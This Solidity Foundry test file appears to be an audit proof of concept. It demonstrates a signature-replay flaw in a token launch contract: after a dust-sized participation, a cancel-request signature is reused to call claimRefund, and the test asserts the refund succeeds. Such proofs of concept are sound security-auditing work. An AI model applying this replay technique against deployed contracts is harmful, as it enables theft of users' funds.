// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupLaunchGroup();
        _setMinZero();

        ParticipationRequest memory pReq = _createDustParticipationRequest();
        bytes memory pSig = _signRequest(abi.encode(pReq));
        _participateDust(pReq, pSig);

        CancelParticipationRequest memory cReq = _createCancelRequest(pReq.requestExpiresAt);
        bytes memory cSig = _signRequest(abi.encode(cReq));

        _completeGroup();

        ClaimRefundRequest memory rReq = _createClaimRequest(pReq.requestExpiresAt);
        uint256 balBefore = currency.balanceOf(user1);

        vm.prank(user1);
        bool ok = _bypass(
            "claimRefund with replayed cancel signature",
            address(launch),
            abi.encodeWithSelector(Launch.claimRefund.selector, rReq, cSig)
        );
        assertTrue(ok, "replay failed");

        uint256 balAfter = currency.balanceOf(user1);
        assertEq(balAfter, balBefore + 1, "no refund received");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "tokenAmount not zeroed");
        assertEq(info.currencyAmount, 0, "currencyAmount not zeroed");
    }

    function _setMinZero() private {
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        settings.minTokenAmountPerUser = 0;
        _updateLaunchGroupSettings(settings);
    }

    function _createDustParticipationRequest() private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _participateDust(ParticipationRequest memory req, bytes memory sig) private {
        uint256 amount = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _createCancelRequest(uint256 expiresAt) private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: expiresAt
        });
    }

    function _createClaimRequest(uint256 expiresAt) private view returns (ClaimRefundRequest memory) {
        return ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: expiresAt
        });
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
